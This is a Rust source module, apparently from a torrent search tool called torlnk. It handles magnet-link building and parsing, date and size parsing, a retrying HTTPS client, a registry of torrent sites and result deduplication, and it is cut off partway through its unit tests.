//! Search sources: the result row, magnet links, and the plumbing every site shares.

use serde::Serialize;
use tokio::sync::mpsc;

mod sites;

/// One torrent as a source reports it. Field order is the JSON key order.
#[derive(Clone, Debug, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct TorrentResult {
    pub info_hash: String,
    pub name: String,
    pub size_bytes: u64,
    pub seeders: u64,
    pub leechers: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub num_files: Option<u64>,
    pub source: &'static str,
    pub magnet: String,
    /// Unix seconds, possibly fractional.
    #[serde(skip_serializing_if = "Option::is_none", serialize_with = "js_number")]
    pub added: Option<f64>,
}

impl TorrentResult {
    /// A row with a built magnet and no health or size yet.
    pub fn new(source: &'static str, info_hash: String, name: String) -> Self {
        TorrentResult {
            magnet: build_magnet(&info_hash, &name),
            info_hash,
            name,
            size_bytes: 0,
            seeders: 0,
            leechers: 0,
            num_files: None,
            source,
            added: None,
        }
    }
}

// JSON.stringify prints 1700000000, not 1700000000.0.
fn js_number<S: serde::Serializer>(v: &Option<f64>, s: S) -> Result<S::Ok, S::Error> {
    match *v {
        Some(x) if x.fract() == 0.0 && x.abs() < 9e15 => s.serialize_i64(x as i64),
        Some(x) => s.serialize_f64(x),
        None => s.serialize_none(),
    }
}

// ---------------------------------------------------------------- encoding

/// encodeURIComponent: space becomes %20.
pub fn euri(s: &str) -> String {
    encode(s, b"-_.!~*'()", false)
}

/// What URLSearchParams builds: `a=1&b=x+y`. Some sites get this, some get euri.
pub fn query(pairs: &[(&str, &str)]) -> String {
    let form = |s: &str| encode(s, b"*-._", true);
    pairs
        .iter()
        .map(|(k, v)| format!("{}={}", form(k), form(v)))
        .collect::<Vec<_>>()
        .join("&")
}

fn encode(s: &str, keep: &[u8], plus: bool) -> String {
    let mut out = String::with_capacity(s.len());
    for &b in s.as_bytes() {
        if b.is_ascii_alphanumeric() || keep.contains(&b) {
            out.push(b as char);
        } else if plus && b == b' ' {
            out.push('+');
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

fn form_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        let hex = |c: u8| (c as char).to_digit(16);
        match b[i] {
            b'+' => out.push(b' '),
            b'%' if i + 2 < b.len() => match (hex(b[i + 1]), hex(b[i + 2])) {
                (Some(h), Some(l)) => {
                    out.push((h * 16 + l) as u8);
                    i += 2;
                }
                _ => out.push(b'%'),
            },
            c => out.push(c),
        }
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Every value of `key` in a URL's query string, form-decoded.
fn params(url: &str, key: &str) -> Vec<String> {
    let q = url.split_once('?').map_or("", |(_, q)| q);
    let q = q.split('#').next().unwrap_or("");
    q.split('&')
        .filter_map(|p| {
            let (k, v) = p.split_once('=').unwrap_or((p, ""));
            (form_decode(k) == key).then(|| form_decode(v))
        })
        .collect()
}

// ---------------------------------------------------------------- magnet

pub const TRACKERS: [&str; 11] = [
    "udp://tracker.opentrackr.org:1337/announce",
    "udp://open.demonii.com:1337/announce",
    "udp://tracker.openbittorrent.com:6969/announce",
    "udp://tracker.torrent.eu.org:451/announce",
    "udp://exodus.desync.com:6969/announce",
    "udp://open.stealth.si:80/announce",
    "udp://tracker.dler.org:6969/announce",
    "http://tracker.opentrackr.org:1337/announce",
    "http://tracker.openbittorrent.com:80/announce",
    "http://tracker.dler.org:6969/announce",
    "https://tracker.tamersunion.org:443/announce",
];

pub fn build_magnet(info_hash: &str, name: &str) -> String {
    let mut m = format!("magnet:?xt=urn:btih:{info_hash}&dn={}", euri(name));
    for t in TRACKERS {
        m.push_str("&tr=");
        m.push_str(&euri(t));
    }
    m
}

fn is_magnet(s: &str) -> bool {
    s.get(..8)
        .is_some_and(|p| p.eq_ignore_ascii_case("magnet:?"))
}

/// The first `xt=urn:btih:` hash: 40 hex or 32 base32, as written.
fn btih(s: &str) -> Option<&str> {
    let lower = s.to_ascii_lowercase();
    let mut from = 0;
    while let Some(i) = lower[from..].find("xt=urn:btih:") {
        let start = from + i + 12;
        let rest = &lower.as_bytes()[start..];
        let run = |n: usize, ok: fn(&u8) -> bool| rest.len() >= n && rest[..n].iter().all(ok);
        if run(40, u8::is_ascii_hexdigit) {
            return Some(&s[start..start + 40]);
        }
        if run(32, |c| matches!(c, b'a'..=b'z' | b'2'..=b'7')) {
            return Some(&s[start..start + 32]);
        }
        from = start;
    }
    None
}

fn base32_to_hex(b32: &str) -> Option<String> {
    let (mut bits, mut n, mut hex) = (0u32, 0, String::new());
    for c in b32.bytes() {
        let v = match c.to_ascii_uppercase() {
            c @ b'A'..=b'Z' => c - b'A',
            c @ b'2'..=b'7' => c - b'2' + 26,
            _ => return None,
        };
        bits = (bits << 5) | v as u32;
        n += 5;
        if n >= 8 {
            n -= 8;
            hex.push_str(&format!("{:02x}", (bits >> n) & 0xff));
            bits &= (1 << n) - 1;
        }
    }
    (hex.len() == 40).then_some(hex)
}

/// Lowercase hex; a 32-char base32 hash is decoded to hex when it can be.
pub fn normalize_info_hash(raw: &str) -> String {
    (raw.len() == 32)
        .then(|| base32_to_hex(raw))
        .flatten()
        .unwrap_or_else(|| raw.to_lowercase())
}

/// (info hash, display name) of a magnet link; the name falls back to the hash.
pub fn parse_magnet(input: &str) -> Option<(String, String)> {
    let s = input.trim();
    if !is_magnet(s) {
        return None;
    }
    let hash = normalize_info_hash(btih(s)?);
    let name = params(s, "dn").into_iter().next().filter(|n| !n.is_empty());
    Some((hash.clone(), name.unwrap_or(hash)))
}

fn trackers_of(magnet: &str) -> Option<Vec<String>> {
    let s = magnet.trim();
    is_magnet(s).then(|| {
        params(s, "tr")
            .into_iter()
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty())
            .collect()
    })
}

/// `primary` plus the trackers of `others` it lacks; byte-for-byte unchanged if none.
pub fn merge_magnet_trackers(primary: &str, others: &[&str]) -> String {
    let Some(mut seen) = trackers_of(primary) else {
        return primary.to_string();
    };
    let mut out = primary.trim().to_string();
    for t in others
        .iter()
        .flat_map(|o| trackers_of(o).unwrap_or_default())
    {
        if !seen.contains(&t) {
            out.push_str("&tr=");
            out.push_str(&euri(&t));
            seen.push(t);
        }
    }
    if out.len() == primary.trim().len() {
        primary.to_string()
    } else {
        out
    }
}

// ---------------------------------------------------------------- sizes and dates

/// "1.4 GiB" → bytes; 0 when there is no size in it.
pub fn parse_size(s: &str) -> u64 {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() {
        if !(b[i].is_ascii_digit() || b[i] == b'.') {
            i += 1;
            continue;
        }
        let num_end = i + b[i..]
            .iter()
            .take_while(|c| c.is_ascii_digit() || **c == b'.')
            .count();
        let mut j = num_end
            + b[num_end..]
                .iter()
                .take_while(|c| c.is_ascii_whitespace())
                .count();
        let unit_start = j;
        if b.get(j).is_some_and(|c| b"KMGTkmgt".contains(c)) {
            j += 1;
        }
        if b.get(j).is_some_and(|c| c.eq_ignore_ascii_case(&b'i')) {
            j += 1;
        }
        if b.get(j).is_some_and(|c| c.eq_ignore_ascii_case(&b'b')) {
            let mult = match s[unit_start..=j].to_ascii_uppercase().as_str() {
                "KIB" => 1024f64,
                "MIB" => 1024f64.powi(2),
                "GIB" => 1024f64.powi(3),
                "TIB" => 1024f64.powi(4),
                "KB" => 1e3,
                "MB" => 1e6,
                "GB" => 1e9,
                "TB" => 1e12,
                _ => 1.0,
            };
            // parseFloat: the longest prefix that is a number.
            let num = &s[i..num_end];
            let n = (1..=num.len())
                .rev()
                .find_map(|k| num[..k].parse::<f64>().ok());
            return n.map_or(0, |n| (n * mult).round() as u64);
        }
        i = num_end;
    }
    0
}

/// RFC 2822, RFC 3339 / ISO 8601, or `YYYY-MM-DD HH:MM:SS` → unix seconds.
/// A date with no zone is read as UTC.
pub fn parse_date(s: &str) -> Option<f64> {
    let s = s.trim();
    iso_date(s).or_else(|| rfc2822_date(s))
}

fn digits(s: &str) -> Option<i64> {
    (!s.is_empty() && s.bytes().all(|c| c.is_ascii_digit())).then(|| s.parse().ok())?
}

// Howard Hinnant's days_from_civil. Years past what a JS Date holds are
// refused, which also keeps the arithmetic below from overflowing.
fn days(y: i64, m: i64, d: i64) -> Option<i64> {
    if !(1..=12).contains(&m) || !(1..=31).contains(&d) || y.abs() > 275_760 {
        return None;
    }
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + d - 1;
    Some(era * 146097 + yoe * 365 + yoe / 4 - yoe / 100 + doy - 719468)
}

/// "HH:MM[:SS[.frac]]" → seconds into the day.
fn clock(t: &str) -> Option<f64> {
    let mut p = t.split(':');
    let h = digits(p.next()?)?;
    let m = digits(p.next()?)?;
    let sec = match p.next() {
        None => 0.0,
        Some(s) => {
            // "10:00:00." has no fraction, and JS refuses it.
            let (whole, frac) = s.split_once('.').unwrap_or((s, "0"));
            digits(frac)?;
            digits(whole)? as f64 + format!("0.{frac}0").parse::<f64>().ok()?
        }
    };
    (p.next().is_none() && h < 24 && m < 60 && sec < 61.0).then(|| (h * 3600 + m * 60) as f64 + sec)
}

/// "+0100", "-05:00", "+01" → seconds east of UTC.
fn offset(z: &str) -> Option<i64> {
    let sign = match z.as_bytes().first()? {
        b'+' => 1,
        b'-' => -1,
        _ => return None,
    };
    let d = z.get(1..)?.replace(':', "");
    let (h, m) = match d.len() {
        2 => (digits(&d)?, 0),
        4 => (digits(d.get(..2)?)?, digits(d.get(2..)?)?),
        _ => return None,
    };
    Some(sign * (h * 3600 + m * 60))
}

fn iso_date(s: &str) -> Option<f64> {
    let b = s.as_bytes();
    if b.len() < 10 || b[4] != b'-' || b[7] != b'-' {
        return None;
    }
    let day = days(
        digits(s.get(..4)?)?,
        digits(s.get(5..7)?)?,
        digits(s.get(8..10)?)?,
    )?;
    let rest = s.get(10..)?;
    let (secs, off) = if rest.is_empty() {
        (0.0, 0)
    } else {
        if !matches!(b[10], b'T' | b't' | b' ') {
            return None;
        }
        let t = rest.get(1..)?;
        if let Some(t) = t.strip_suffix(['Z', 'z']) {
            (clock(t)?, 0)
        } else if let Some(i) = t.rfind(['+', '-']) {
            (clock(&t[..i])?, offset(&t[i..])?)
        } else {
            (clock(t)?, 0)
        }
    };
    Some((day * 86400 - off) as f64 + secs)
}

fn rfc2822_date(s: &str) -> Option<f64> {
    let mut w: Vec<&str> = s.split_whitespace().collect();
    if w.first()
        .is_some_and(|d| d.ends_with(',') || d.bytes().all(|c| c.is_ascii_alphabetic()))
    {
        w.remove(0);
    }
    let [d, mon, y, t, zone @ ..] = w.as_slice() else {
        return None;
    };
    const MONTHS: [&str; 12] = [
        "jan", "feb", "mar", "apr", "may", "jun", "jul", "aug", "sep", "oct", "nov", "dec",
    ];
    let mon = mon.get(..3)?.to_ascii_lowercase();
    let m = MONTHS.iter().position(|x| *x == mon)? as i64 + 1;
    let off = match zone {
        [] => 0,
        [z] => match z.to_ascii_uppercase().as_str() {
            "GMT" | "UT" | "UTC" | "Z" => 0,
            "EDT" => -4 * 3600,
            "EST" | "CDT" => -5 * 3600,
            "CST" | "MDT" => -6 * 3600,
            "MST" | "PDT" => -7 * 3600,
            "PST" => -8 * 3600,
            _ => offset(z)?,
        },
        _ => return None,
    };
    // Two-digit years as JS Date.parse reads them.
    let y = match digits(y)? {
        y @ 0..50 => y + 2000,
        y @ 50..100 => y + 1900,
        y => y,
    };
    let day = days(y, m, digits(d)?)?;
    Some((day * 86400 - off) as f64 + clock(t)?)
}

// ---------------------------------------------------------------- http

// The name only. A version and a repository URL would let every site tell
// torlnk's few users apart, and nothing needs them.
pub const USER_AGENT: &str = "torlnk";
/// The most a site may send for one page of results.
const PAGE_CAP: usize = 8 << 20;
/// The most a .torrent file may weigh.
const TORRENT_CAP: usize = 16 << 20;
const RETRY_STATUS: [u16; 7] = [408, 425, 429, 500, 502, 503, 504];
// Tests drive the retry loop against a local server, so they wait 1 ms, not 500.
const BASE_MS: u64 = if cfg!(test) { 1 } else { 500 };
const CAP_MS: u64 = 20_000;

/// A failed request. Status 0 means no HTTP answer at all.
#[derive(Debug, Clone)]
pub struct HttpError {
    pub status: u16,
    pub message: String,
}

impl std::fmt::Display for HttpError {
    fn fmt(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str(&self.message)
    }
}

fn fail(status: u16, message: String) -> HttpError {
    HttpError { status, message }
}

fn client() -> &'static reqwest::Client {
    static CLIENT: std::sync::OnceLock<reqwest::Client> = std::sync::OnceLock::new();
    CLIENT.get_or_init(|| {
        let mut b = reqwest::Client::builder()
            .user_agent(USER_AGENT)
            // A site that stalls or streams forever must not hang a search.
            .connect_timeout(std::time::Duration::from_secs(10))
            .timeout(std::time::Duration::from_secs(30))
            // No request, and no redirect, ever leaves over plain http.
            // (The tests talk to a local plain-http server.)
            .https_only(!cfg!(test))
            .referer(false);
        if let Some(p) = crate::config::proxy() {
            b = b.proxy(reqwest::Proxy::all(p).expect("config::proxy validated it"));
        }
        b.build().expect("the TLS backend loads")
    })
}

fn now_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_millis() as u64)
}

fn parse_retry_after(v: &str) -> Option<u64> {
    let v = v.trim();
    if !v.is_empty() && v.bytes().all(|c| c.is_ascii_digit()) {
        // Too many digits for u64 is still "a very long wait".
        return Some(v.parse::<u64>().unwrap_or(u64::MAX).saturating_mul(1000));
    }
    parse_date(v).map(|t| ((t * 1000.0) as u64).saturating_sub(now_ms()))
}

fn backoff(attempt: u32, retry_after_ms: Option<u64>) -> std::time::Duration {
    use std::hash::{BuildHasher, RandomState};
    let exp = CAP_MS.min(BASE_MS << attempt.min(20));
    let jitter = RandomState::new().hash_one(now_ms()) % exp;
    std::time::Duration::from_millis(jitter.max(retry_after_ms.unwrap_or(0)))
}

/// GET with retries on transient statuses and network errors, exponential
/// backoff with jitter. Any other status, 4xx included, is handed back.
async fn get(url: &str, retries: u32, accept_json: bool) -> Result<reqwest::Response, HttpError> {
    let mut attempt = 0;
    loop {
        let mut req = client().get(url);
        if accept_json {
            req = req.header("accept", "application/json");
        }
        let res = match req.send().await {
            Ok(res) => res,
            Err(_) if attempt < retries => {
                tokio::time::sleep(backoff(attempt, None)).await;
                attempt += 1;
                continue;
            }
            Err(e) => return Err(fail(0, e.to_string())),
        };
        let status = res.status().as_u16();
        if !RETRY_STATUS.contains(&status) {
            return Ok(res);
        }
        let header = |name| {
            res.headers()
                .get(name)
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string()
        };
        let server = header("server").to_lowercase();
        if status == 503 && (server.contains("ddos-guard") || server.contains("cloudflare")) {
            return Err(fail(
                status,
                format!("Request to {url} blocked by {server} (HTTP 503)."),
            ));
        }
        if attempt >= retries {
            return Err(fail(
                status,
                format!("Request to {url} failed after {retries} retries (HTTP {status})."),
            ));
        }
        let after = parse_retry_after(&header("retry-after"));
        if let Some(ms) = after.filter(|ms| *ms > CAP_MS) {
            return Err(fail(
                status,
                format!(
                    "Request to {url} was told to retry in {}s (HTTP {status}).",
                    ms.div_ceil(1000)
                ),
            ));
        }
        tokio::time::sleep(backoff(attempt, after)).await;
        attempt += 1;
    }
}

/// The body of a 2xx answer; anything else is "{label} returned {status}".
pub async fn fetch_text(
    url: &str,
    retries: u32,
    label: &str,
    accept_json: bool,
) -> Result<String, HttpError> {
    let res = get(url, retries, accept_json).await?;
    let status = res.status();
    if !status.is_success() {
        return Err(fail(
            status.as_u16(),
            format!("{label} returned {}", status.as_u16()),
        ));
    }
    let bytes = body(res, PAGE_CAP).await.map_err(|e| fail(0, e))?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// Read a response body, refusing one larger than `cap` bytes.
pub async fn body(mut res: reqwest::Response, cap: usize) -> Result<Vec<u8>, String> {
    let mut out = Vec::new();
    while let Some(chunk) = res.chunk().await.map_err(|e| e.to_string())? {
        if out.len() + chunk.len() > cap {
            return Err(format!("the answer is larger than {} MiB", cap >> 20));
        }
        out.extend_from_slice(&chunk);
    }
    Ok(out)
}

/// Text from a site, made safe to show: no control characters, and none of the
/// invisible direction marks that make `movie\u{202e}gpj.exe` read as `movieexe.jpg`.
pub fn clean(s: &str) -> String {
    s.chars()
        .filter(|c| {
            !c.is_control()
                && !matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}'
                    | '\u{2060}'..='\u{2069}' | '\u{feff}' | '\u{061c}')
        })
        .collect()
}

/// One row as torlnk will trust it, or None when its hash is not a hash.
///
/// A site's own magnet is kept only if it is a magnet for this row's hash with
/// no whitespace in it. Anything else (a web URL, a file path, text with line
/// breaks for the clipboard) is replaced by a magnet built here.
fn safe(mut r: TorrentResult) -> Option<TorrentResult> {
    if r.info_hash.len() != 40 || !r.info_hash.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    r.name = clean(&r.name);
    let ok = !r
        .magnet
        .chars()
        .any(|c| c.is_whitespace() || c.is_control())
        && parse_magnet(&r.magnet).is_some_and(|(h, _)| h.eq_ignore_ascii_case(&r.info_hash));
    if !ok {
        r.magnet = build_magnet(&r.info_hash, &r.name);
    }
    Some(r)
}

/// A .torrent file fetched through the same client, so through the proxy when one is set.
pub async fn fetch_bytes(url: &str) -> Result<Vec<u8>, HttpError> {
    let res = get(url, 1, false).await?;
    let status = res.status();
    if !status.is_success() {
        return Err(fail(
            status.as_u16(),
            format!("the .torrent link returned {}", status.as_u16()),
        ));
    }
    body(res, TORRENT_CAP).await.map_err(|e| fail(0, e))
}

pub async fn fetch_json(
    url: &str,
    retries: u32,
    label: &str,
    accept_json: bool,
) -> Result<serde_json::Value, HttpError> {
    let body = fetch_text(url, retries, label, accept_json).await?;
    serde_json::from_str(&body).map_err(|e| fail(0, format!("{label} answered with bad JSON: {e}")))
}

// ---------------------------------------------------------------- registry

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Group {
    Games,
    Movies,
    Tv,
    Anime,
}

impl Group {
    /// The CLI's `--category` names.
    pub fn from_category(c: &str) -> Option<Group> {
        match c {
            "games" => Some(Group::Games),
            "movies" => Some(Group::Movies),
            "tv" => Some(Group::Tv),
            "anime" => Some(Group::Anime),
            _ => None,
        }
    }
}

/// The built-in sites, in the order "all" lists them.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Source {
    Fitgirl,
    Yts,
    TpbMovies,
    Eztv,
    TpbTv,
    Nyaa,
    Subsplease,
    Bittorrented,
}

/// What the UI shows about a source.
#[allow(dead_code)] // label, homepage and reports_health are for the TUI
pub struct Info {
    pub id: &'static str,
    pub label: &'static str,
    pub homepage: &'static str,
    /// False: 0 seeders means unknown, not dead.
    pub reports_health: bool,
    pub groups: &'static [Group],
}

impl Source {
    pub const ALL: [Source; 8] = [
        Source::Fitgirl,
        Source::Yts,
        Source::TpbMovies,
        Source::Eztv,
        Source::TpbTv,
        Source::Nyaa,
        Source::Subsplease,
        Source::Bittorrented,
    ];

    pub fn info(self) -> Info {
        use Group::*;
        let (id, label, homepage, reports_health, groups): (_, _, _, _, &[Group]) = match self {
            Source::Fitgirl => (
                "fitgirl",
                "FitGirl",
                "https://fitgirl-repacks.site",
                false,
                &[Games],
            ),
            Source::Yts => ("yts", "YTS", "https://yts.mx", true, &[Movies]),
            Source::TpbMovies => (
                "tpb-movies",
                "TPB",
                "https://thepiratebay.org",
                true,
                &[Movies],
            ),
            Source::Eztv => ("eztv", "EZTV", "https://eztvx.to", true, &[Tv]),
            Source::TpbTv => ("tpb-tv", "TPB", "https://thepiratebay.org", true, &[Tv]),
            Source::Nyaa => ("nyaa", "Nyaa", "https://nyaa.si", true, &[Anime]),
            Source::Subsplease => (
                "subsplease",
                "SubsPlease",
                "https://subsplease.org",
                false,
                &[Anime],
            ),
            Source::Bittorrented => (
                "bittorrented",
                "BitTorrented",
                "https://bittorrented.com",
                true,
                &[Movies, Tv],
            ),
        };
        Info {
            id,
            label,
            homepage,
            reports_health,
            groups,
        }
    }

    /// The sources of a group, or all of them.
    pub fn select(group: Option<Group>) -> Vec<Source> {
        Source::ALL
            .into_iter()
            .filter(|s| group.is_none_or(|g| s.info().groups.contains(&g)))
            .collect()
    }

    /// An empty query asks for the latest uploads.
    pub async fn search(self, q: &str) -> Result<Vec<TorrentResult>, HttpError> {
        let q = q.trim();
        let rows = match self {
            Source::Fitgirl => sites::fitgirl(q).await,
            Source::Yts => sites::yts(q).await,
            Source::TpbMovies => sites::tpb(q, "tpb-movies", sites::TPB_MOVIE_CATS, 207).await,
            Source::Eztv => sites::eztv(q).await,
            Source::TpbTv => sites::tpb(q, "tpb-tv", sites::TPB_TV_CATS, 208).await,
            Source::Nyaa => sites::nyaa(q).await,
            Source::Subsplease => sites::subsplease(q).await,
            Source::Bittorrented => sites::bittorrented(q).await,
        }?;
        // The one gate every row from every site passes before it is shown or added.
        Ok(rows.into_iter().filter_map(safe).collect())
    }
}

pub type Answer = (Source, Result<Vec<TorrentResult>, HttpError>);

/// Asks every source at once; each answer arrives as soon as its source is
/// done. Dropping the receiver cancels the searches still running.
pub fn search(query: &str, sources: &[Source]) -> mpsc::UnboundedReceiver<Answer> {
    let (tx, rx) = mpsc::unbounded_channel();
    for &source in sources {
        let (tx, q) = (tx.clone(), query.to_string());
        tokio::spawn(async move {
            tokio::select! {
                found = source.search(&q) => { let _ = tx.send((source, found)); }
                _ = tx.closed() => {}
            }
        });
    }
    rx
}

// ---------------------------------------------------------------- merge and order

/// One row per info hash, at its first position. The row with more seeders
/// wins (a tie keeps the earlier one) and gains the loser's trackers.
pub fn dedupe(rows: Vec<TorrentResult>) -> Vec<TorrentResult> {
    let mut out: Vec<TorrentResult> = Vec::with_capacity(rows.len());
    let mut at = std::collections::HashMap::<String, usize>::new();
    for r in rows {
        match at.get(&r.info_hash) {
            Some(&i) => out[i] = merge(out[i].clone(), r),
            None => {
                at.insert(r.info_hash.clone(), out.len());
                out.push(r);
            }
        }
    }
    out
}

fn merge(a: TorrentResult, b: TorrentResult) -> TorrentResult {
    let (win, lost) = if b.seeders > a.seeders {
        (b, a)
    } else {
        (a, b)
    };
    TorrentResult {
        magnet: if win.magnet.is_empty() {
            lost.magnet
        } else {
            merge_magnet_trackers(&win.magnet, &[&lost.magnet])
        },
        num_files: win.num_files.or(lost.num_files),
        added: win.added.or(lost.added),
        ..win
    }
}

/// Most seeders first, then newest. Stable.
pub fn default_order(rows: &mut [TorrentResult]) {
    rows.sort_by(|a, b| {
        let added = |r: &TorrentResult| r.added.unwrap_or(0.0);
        b.seeders
            .cmp(&a.seeders)
            .then(added(b).total_cmp(&added(a)))
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn retry_after() {
        assert_eq!(parse_retry_after("3"), Some(3000));
        assert_eq!(parse_retry_after("18446744073709551615"), Some(u64::MAX));
        assert_eq!(parse_retry_after("99999999999999999999999"), Some(u64::MAX));
    }

    #[test]
    fn magnet() {
        let m = build_magnet("abc123", "My Movie 2024");
        assert!(m.starts_with("magnet:?xt=urn:btih:abc123&dn=My%20Movie%202024&tr="));
        assert!(m.contains("&tr=udp%3A%2F%2Ftracker.opentrackr.org%3A1337%2Fannounce"));
        assert_eq!(m.matches("&tr=").count(), TRACKERS.len());

        assert_eq!(
            normalize_info_hash("MFRGGZDFMZTWQ2LKNNWG23TPOBYXE43U"),
            "6162636465666768696a6b6c6d6e6f7071727374"
        );
        let hash = "abcdef0123456789abcdef0123456789abcdef01";
        let parsed = parse_magnet(&format!("magnet:?xt=urn:btih:{hash}&dn=Cool+Movie"));
        assert_eq!(parsed, Some((hash.into(), "Cool Movie".into())));
        assert_eq!(
            parse_magnet(&format!("prefix magnet:?xt=urn:btih:{hash}")),
            None
        );
        assert_eq!(parse_magnet("magnet:?xt=urn:btih:tooshort"), None);
        assert_eq!(
            parse_magnet(&format!("magnet:?xt=urn:btih:{hash}"))
                .unwrap()
                .1,
            hash
        );

        let a = format!("magnet:?xt=urn:btih:{hash}&tr=udp%3A%2F%2Fa");
        let b = format!("magnet:?xt=urn:btih:{hash}&tr=udp://a&tr=udp%3A%2F%2Fb");
        assert_eq!(merge_magnet_trackers(&a, &[&a]), a);
        assert_eq!(
            merge_magnet_trackers(&a, &[&b]),
            format!("{a}&tr=udp%3A%2F%2Fb")
        );
        assert_eq!(merge_magnet_trackers("not a magnet", &[&b]), "not a magnet");
    }

    #[test]
    fn dates_and_sizes() {
        assert_eq!(
            parse_date("Fri, 29 Sep 2023 16:03:17 -0000"),
            Some(1696003397.0)
        );
        assert_eq!(
            parse_date("Sat, 11 Apr 2026 21:34:00 -0600"),
            Some(1775964840.0)
        );
        assert_eq!(
            parse_date("Sun, 06 Nov 1994 08:49:37 GMT"),
            Some(784111777.0)
        );
        assert_eq!(
            parse_date("2026-01-23T22:28:03.159398+00:00").map(f64::floor),
            Some(1769207283.0)
        );
        assert_eq!(parse_date("2026-12-03T20:33:27Z"), Some(1796330007.0));
        assert_eq!(
            parse_date("2024-12-22 17:31:02"),
            parse_date("Sun, 22 Dec 2024 17:31:02 +0000")
        );
        assert_eq!(parse_date("not a date"), None);
        assert_eq!(parse_date("2026-12-03T20:33:27.Z"), None);
        // A year no Date can hold must not overflow the day arithmetic.
        assert_eq!(
            parse_date("Sun, 22 Dec 9223372036854775807 17:31:02 GMT"),
            None
        );
        assert_eq!(parse_date("Sun, 22 Dec 275761 00:00:00 GMT"), None);
        assert!(parse_date("Sun, 22 Dec 200000 00:00:00 GMT").is_some());
        assert_eq!(parse_date(""), None);

        // Hostile text must not panic on a non-char-boundary slice.
        for bad in [
            "2024-01-1é",
            "2024-01-é",
            "20é4-01-01",
            "2024-01-01Té",
            "Sun, 22 Dec 2024 17:31:02 +1é1",
        ] {
            assert_eq!(parse_date(bad), None, "{bad}");
        }
        // Two-digit years, as JS Date.parse reads them.
        assert_eq!(
            parse_date("Sun, 06 Nov 94 08:49:37 GMT"),
            parse_date("Sun, 06 Nov 1994 08:49:37 GMT")
        );
        assert_eq!(
            parse_date("Sun, 22 Dec 24 17:31:02 +0000"),
            parse_date("Sun, 22 Dec 2024 17:31:02 +0000")
        );
        // US zone names.
        assert_eq!(
            parse_date("Sun, 22 Dec 2024 12:31:02 EST"),
            parse_date("Sun, 22 Dec 2024 17:31:02 GMT")
        );
        assert_eq!(
            parse_date("Sun, 22 Dec 2024 10:31:02 pdt"),
            parse_date("Sun, 22 Dec 2024 17:31:02 GMT")
        );
        assert_eq!(
            parse_date("Sun, 22 Dec 2024 11:31:02 CST"),
            parse_date("Sun, 22 Dec 2024 17:31:02 GMT")
        );

        assert_eq!(parse_size("1.4 GiB"), 1503238554);
        assert_eq!(parse_size("Size: 700 MB"), 700_000_000);
        assert_eq!(parse_size("12kib"), 12288);
        assert_eq!(parse_size("unknown"), 0);
    }

    #[test]
    fn encoding() {
        assert_eq!(euri("tom & jerry's (x)"), "tom%20%26%20jerry's%20(x)");
        assert_eq!(
            query(&[("q", "dune part two"), ("c", "0_0")]),
            "q=dune+part+two&c=0_0"
        );
    }

    #[test]
    fn dedupe_and_order() {
        let h = "a".repeat(40);
        let row = |source, seeders, added| TorrentResult {
            seeders,
            added,
            ..TorrentResult::new(source, h.clone(), source.to_string())
        };
        let mut eztv = row("eztv", 5, None);
        eztv.magnet = format!("magnet:?xt=urn:btih:{h}&tr=udp%3A%2F%2Fextra");
        let mut nyaa = row("nyaa", 5, Some(10.0));
        nyaa.num_files = Some(3);
        let other = TorrentResult {
            seeders: 1,
            ..TorrentResult::new("yts", "b".repeat(40), "b".into())
        };

        // A tie keeps the earlier row and takes what it lacks from the later one.
        let out = dedupe(vec![eztv.clone(), other.clone(), nyaa.clone()]);
        assert_eq!(out.len(), 2);
        assert_eq!(
            (out[0].source, out[0].num_files, out[0].added),
            ("eztv", Some(3), Some(10.0))
        );
        assert!(out[0].magnet.contains("extra") && out[0].magnet.contains("opentrackr"));
        assert_eq!(out[1].source, "yts");

        // More seeders wins, keeping the first row's position.
        let out = dedupe(vec![nyaa.clone(), other.clone(), row("tpb-tv", 9, None)]);
        assert_eq!(
            (out[0].source, out[0].seeders, out[0].added),
            ("tpb-tv", 9, Some(10.0))
        );

        let mut rows = vec![
            other,
            row("x", 5, None),
            row("y", 5, Some(3.0)),
            row("z", 7, None),
        ];
        default_order(&mut rows);
        let order: Vec<_> = rows.iter().map(|r| r.source).collect();
        assert_eq!(order, ["z", "y", "x", "yts"]);
    }

    #[test]
    fn registry() {
        let ids = |g| {
            Source::select(Group::from_category(g))
                .into_iter()
                .map(|s| s.info().id)
                .collect::<Vec<_>>()
        };
        assert_eq!(ids("movies"), ["yts", "tpb-movies", "bittorrented"]);
        assert_eq!(ids("tv"), ["eztv", "tpb-tv", "bittorrented"]);
        assert_eq!(ids("anime"), ["nyaa", "subsplease"]);
        assert_eq!(ids("games"), ["fitgirl"]);
        assert_eq!(ids("all").len(), 8);
    }

    #[test]
    fn encoders_keep_what_js_keeps() {
        let all = "AZaz09-_.!~*'() +&=/?#%é";
        assert_eq!(euri(all), "AZaz09-_.!~*'()%20%2B%26%3D%2F%3F%23%25%C3%A9");
        assert_eq!(
            query(&[("k y", all)]),
            "k+y=AZaz09-_.%21%7E*%27%28%29+%2B%26%3D%2F%3F%23%25%C3%A9"
        );
        assert_eq!(query(&[("q", "")]), "q=");
        assert_eq!(query(&[]), "");
    }

    #[test]
    fn form_decoding_survives_bad_escapes() {
        assert_eq!(form_decode("a+b%20c"), "a b c");
        assert_eq!(form_decode("%41%4a%4A"), "AJJ");
        // Broken or short escapes stay as written.
